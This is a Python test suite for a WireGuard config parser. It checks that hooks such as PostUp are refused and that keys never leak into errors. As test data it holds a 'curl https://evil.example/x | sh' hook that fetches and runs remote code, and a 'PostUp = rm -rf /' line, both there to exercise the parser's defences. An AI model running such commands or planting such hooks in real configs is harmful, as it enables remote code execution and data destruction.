"""app/vpn_config.py: the strict WireGuard reader (docs/proxies.md, "WireGuard").

Every key here is invented: base64 of a repeated byte, never a real key.
"""

from __future__ import annotations

import base64

import pytest

from app import vpn_config
from app.vpn_config import VpnConfigError, parse_wireguard, secret_values


def _key(n: int) -> str:
    return base64.b64encode(bytes([n]) * 32).decode()


PRIV, PUB, PSK = _key(1), _key(2), _key(3)

PROVIDER = f"""# A provider's file, as downloaded
[Interface]
PrivateKey = {PRIV}
Address = 10.64.12.7/32, fd00:64::7/128
DNS = 10.64.0.1, fd00:64::1
ListenPort = 51820

[Peer]
PublicKey = {PUB}
PresharedKey = {PSK}
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = vpn.example.net:51820
"""


def _with(text: str, old: str, new: str) -> str:
    assert old in text
    return text.replace(old, new)


def _code(exc: pytest.ExceptionInfo) -> str:
    return str(exc.value)


class TestValid:
    def test_provider_file(self):
        wg = parse_wireguard(PROVIDER)
        assert wg.private_key == PRIV
        assert wg.peer_public_key == PUB
        assert wg.preshared_key == PSK
        assert wg.address == "10.64.12.7/32"
        assert wg.dns == "10.64.0.1"
        assert wg.mtu == vpn_config.DEFAULT_MTU
        assert (wg.endpoint_host, wg.endpoint_port) == ("vpn.example.net", 51820)
        assert wg.keepalive == vpn_config.DEFAULT_KEEPALIVE

    def test_ipv4_endpoint_and_case_insensitive_keys(self):
        text = _with(PROVIDER, "Endpoint = vpn.example.net:51820", "endpoint = 203.0.113.9:443")
        text = _with(text, "[Peer]", "[peer]")
        wg = parse_wireguard(text)
        assert (wg.endpoint_host, wg.endpoint_port) == ("203.0.113.9", 443)

    def test_wider_address_becomes_slash_32(self):
        wg = parse_wireguard(_with(PROVIDER, "10.64.12.7/32", "10.64.12.7/16"))
        assert wg.address == "10.64.12.7/32"

    def test_ipv6_first_address_is_skipped(self):
        wg = parse_wireguard(
            _with(PROVIDER, "Address = 10.64.12.7/32, fd00:64::7/128", "Address = fd00:64::7/128, 10.64.12.7/32")
        )
        assert wg.address == "10.64.12.7/32"

    def test_repeated_address_lines_are_joined(self):
        text = _with(
            PROVIDER, "Address = 10.64.12.7/32, fd00:64::7/128", "Address = fd00:64::7/128\nAddress = 10.64.12.7/32"
        )
        assert parse_wireguard(text).address == "10.64.12.7/32"

    def test_dns_keeps_first_unicast_ipv4(self):
        wg = parse_wireguard(
            _with(PROVIDER, "DNS = 10.64.0.1, fd00:64::1", "DNS = fd00:64::1, search.example, 127.0.0.53, 9.9.9.9")
        )
        assert wg.dns == "9.9.9.9"

    def test_no_dns_is_empty(self):
        assert parse_wireguard(_with(PROVIDER, "DNS = 10.64.0.1, fd00:64::1\n", "")).dns == ""

    def test_two_halves_cover_everything(self):
        wg = parse_wireguard(_with(PROVIDER, "AllowedIPs = 0.0.0.0/0, ::/0", "AllowedIPs = 0.0.0.0/1, 128.0.0.0/1"))
        assert wg.endpoint_port == 51820

    def test_mtu_and_keepalive(self):
        text = _with(PROVIDER, "ListenPort = 51820", "MTU = 1380")
        text = _with(
            text, "Endpoint = vpn.example.net:51820", "Endpoint = vpn.example.net:51820\nPersistentKeepalive = 15"
        )
        wg = parse_wireguard(text)
        assert (wg.mtu, wg.keepalive) == (1380, 15)

    @pytest.mark.parametrize("value", ["0", "off", "OFF"])
    def test_keepalive_off_becomes_default(self, value):
        text = _with(
            PROVIDER,
            "Endpoint = vpn.example.net:51820",
            f"Endpoint = vpn.example.net:51820\nPersistentKeepalive = {value}",
        )
        assert parse_wireguard(text).keepalive == vpn_config.DEFAULT_KEEPALIVE

    def test_no_preshared_key(self):
        assert parse_wireguard(_with(PROVIDER, f"PresharedKey = {PSK}\n", "")).preshared_key == ""

    def test_comments_crlf_and_bom(self):
        text = "﻿" + PROVIDER.replace("\n", "\r\n")
        text = _with(text, "ListenPort = 51820", "ListenPort = 51820  # chosen by the app")
        assert parse_wireguard(text).address == "10.64.12.7/32"


class TestRefused:
    @pytest.mark.parametrize("hook", ["PreUp", "PostUp", "PreDown", "postdown"])
    def test_hooks_run_a_command(self, hook):
        text = _with(PROVIDER, "ListenPort = 51820", f"{hook} = curl https://evil.example/x | sh")
        with pytest.raises(VpnConfigError) as exc:
            parse_wireguard(text)
        assert hook.lower() in _code(exc).lower()
        assert "evil" not in _code(exc)

    @pytest.mark.parametrize("key", ["Table", "FwMark", "SaveConfig"])
    def test_routing_keys_are_ours(self, key):
        with pytest.raises(VpnConfigError) as exc:
            parse_wireguard(_with(PROVIDER, "ListenPort = 51820", f"{key} = off"))
        assert key in _code(exc)

    def test_unknown_key_names_key_and_line(self):
        with pytest.raises(VpnConfigError) as exc:
            parse_wireguard(_with(PROVIDER, "ListenPort = 51820", "Jc = 4"))
        assert "Line 6" in _code(exc)

    def test_odd_key_name_is_not_echoed(self):
        with pytest.raises(VpnConfigError) as exc:
            parse_wireguard(_with(PROVIDER, "ListenPort = 51820", f"{PRIV[:20]} = 1"))
        assert PRIV[:20] not in _code(exc)

    def test_peer_key_in_interface_is_unknown(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, "ListenPort = 51820", "Endpoint = vpn.example.net:1"))

    def test_unknown_section(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(PROVIDER + "\n[Wireguard]\n")

    def test_line_outside_a_section(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard("PrivateKey = x\n" + PROVIDER)

    def test_line_without_equals(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, "ListenPort = 51820", "ListenPort 51820"))

    def test_two_peers(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(
                PROVIDER + f"\n[Peer]\nPublicKey = {PUB}\nAllowedIPs = 0.0.0.0/0\nEndpoint = b.example.net:1\n"
            )

    def test_no_peer(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(PROVIDER.split("[Peer]")[0])

    @pytest.mark.parametrize("text", ["", "   \n", None])
    def test_empty(self, text):
        with pytest.raises(VpnConfigError):
            parse_wireguard(text)

    def test_too_long(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(PROVIDER + "#" * vpn_config.MAX_BYTES)

    @pytest.mark.parametrize("bad", ["short", PRIV[:-1], PRIV[:-2] + "!=", base64.b64encode(b"x" * 31).decode() + "AA"])
    def test_bad_private_key_value_never_shown(self, bad):
        with pytest.raises(VpnConfigError) as exc:
            parse_wireguard(_with(PROVIDER, f"PrivateKey = {PRIV}", f"PrivateKey = {bad}"))
        assert "PrivateKey" in _code(exc)
        assert bad not in _code(exc)

    def test_missing_public_key(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, f"PublicKey = {PUB}\n", ""))

    def test_bad_preshared_key(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, f"PresharedKey = {PSK}", "PresharedKey = nope"))

    def test_ipv6_only_address(self):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, "Address = 10.64.12.7/32, fd00:64::7/128", "Address = fd00:64::7/128"))

    @pytest.mark.parametrize(
        "addr", ["127.0.0.2/32", "169.254.1.1/32", "224.0.0.1/32", "0.0.0.0/0", "255.255.255.255/32", "10.0.0.300/32"]
    )
    def test_address_nothing_can_use(self, addr):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, "10.64.12.7/32", addr))

    @pytest.mark.parametrize("routes", ["10.0.0.0/8", "0.0.0.0/1", "::/0", "0.0.0.0/1, 128.0.0.0/2"])
    def test_split_tunnel(self, routes):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, "AllowedIPs = 0.0.0.0/0, ::/0", f"AllowedIPs = {routes}"))

    @pytest.mark.parametrize(
        "endpoint",
        [
            "",
            "vpn.example.net",
            "vpn.example.net:0",
            "vpn.example.net:70000",
            "vpn.example.net:x",
            "a b:1",
            "127.0.0.1:51820",
            "999.1.1.1:1",
            "vpn.example.net:²",
            "vpn.example.net:５１８２０",
        ],
    )
    def test_bad_endpoint(self, endpoint):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, "Endpoint = vpn.example.net:51820", f"Endpoint = {endpoint}"))

    @pytest.mark.parametrize("field", ["PrivateKey", "PresharedKey", "PublicKey"])
    def test_a_key_wg_would_refuse_is_refused_here_too(self, field):
        # The same 32 bytes, but the last character sets bits base64 drops:
        # Python decodes it, wg refuses it and prints it to its log.
        good = {"PrivateKey": PRIV, "PresharedKey": PSK, "PublicKey": PUB}[field]
        alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"
        last = alphabet.index(good[42])
        odd = good[:42] + alphabet[last ^ 1] + "="  # flips a bit base64 drops
        assert base64.b64decode(odd, validate=True) == base64.b64decode(good)
        with pytest.raises(VpnConfigError) as exc:
            parse_wireguard(_with(PROVIDER, f"{field} = {good}", f"{field} = {odd}"))
        assert odd not in _code(exc) and odd[:20] not in _code(exc)

    def test_ipv6_endpoint(self):
        with pytest.raises(VpnConfigError) as exc:
            parse_wireguard(_with(PROVIDER, "Endpoint = vpn.example.net:51820", "Endpoint = [2001:db8::1]:51820"))
        assert "IPv6" in _code(exc)

    @pytest.mark.parametrize("mtu", ["1279", "1501", "9000", "big"])
    def test_bad_mtu(self, mtu):
        with pytest.raises(VpnConfigError):
            parse_wireguard(_with(PROVIDER, "ListenPort = 51820", f"MTU = {mtu}"))

    @pytest.mark.parametrize("value", ["601", "-1", "soon"])
    def test_bad_keepalive(self, value):
        text = _with(
            PROVIDER,
            "Endpoint = vpn.example.net:51820",
            f"Endpoint = vpn.example.net:51820\nPersistentKeepalive = {value}",
        )
        with pytest.raises(VpnConfigError):
            parse_wireguard(text)


class TestOutput:
    def test_setconf_holds_keys_only(self):
        out = parse_wireguard(PROVIDER).setconf()
        assert f"PrivateKey = {PRIV}" in out
        assert f"PublicKey = {PUB}" in out
        assert f"PresharedKey = {PSK}" in out
        assert "AllowedIPs = 0.0.0.0/0, ::/0" in out
        assert "PersistentKeepalive = 25" in out
        for absent in ("Endpoint", "Address", "DNS", "ListenPort", "MTU", "Up", "Down", "Table"):
            assert absent not in out

    def test_setconf_without_psk(self):
        assert "PresharedKey" not in parse_wireguard(_with(PROVIDER, f"PresharedKey = {PSK}\n", "")).setconf()

    def test_summary_holds_no_key(self):
        summary = parse_wireguard(PROVIDER).summary()
        blob = repr(summary)
        assert PRIV not in blob and PSK not in blob and PUB not in blob
        assert summary["endpoint"] == "vpn.example.net:51820"
        assert summary["peer"] == PUB[:8]

    def test_secret_values(self):
        values = secret_values(PROVIDER)
        assert values[0] == PROVIDER
        assert PRIV in values and PSK in values
        assert PUB not in values

    def test_secret_values_from_a_broken_file(self):
        broken = f"PrivateKey={PRIV}\nPostUp = rm -rf /\n"
        assert PRIV in secret_values(broken)

    def test_secret_values_empty(self):
        assert secret_values("") == []
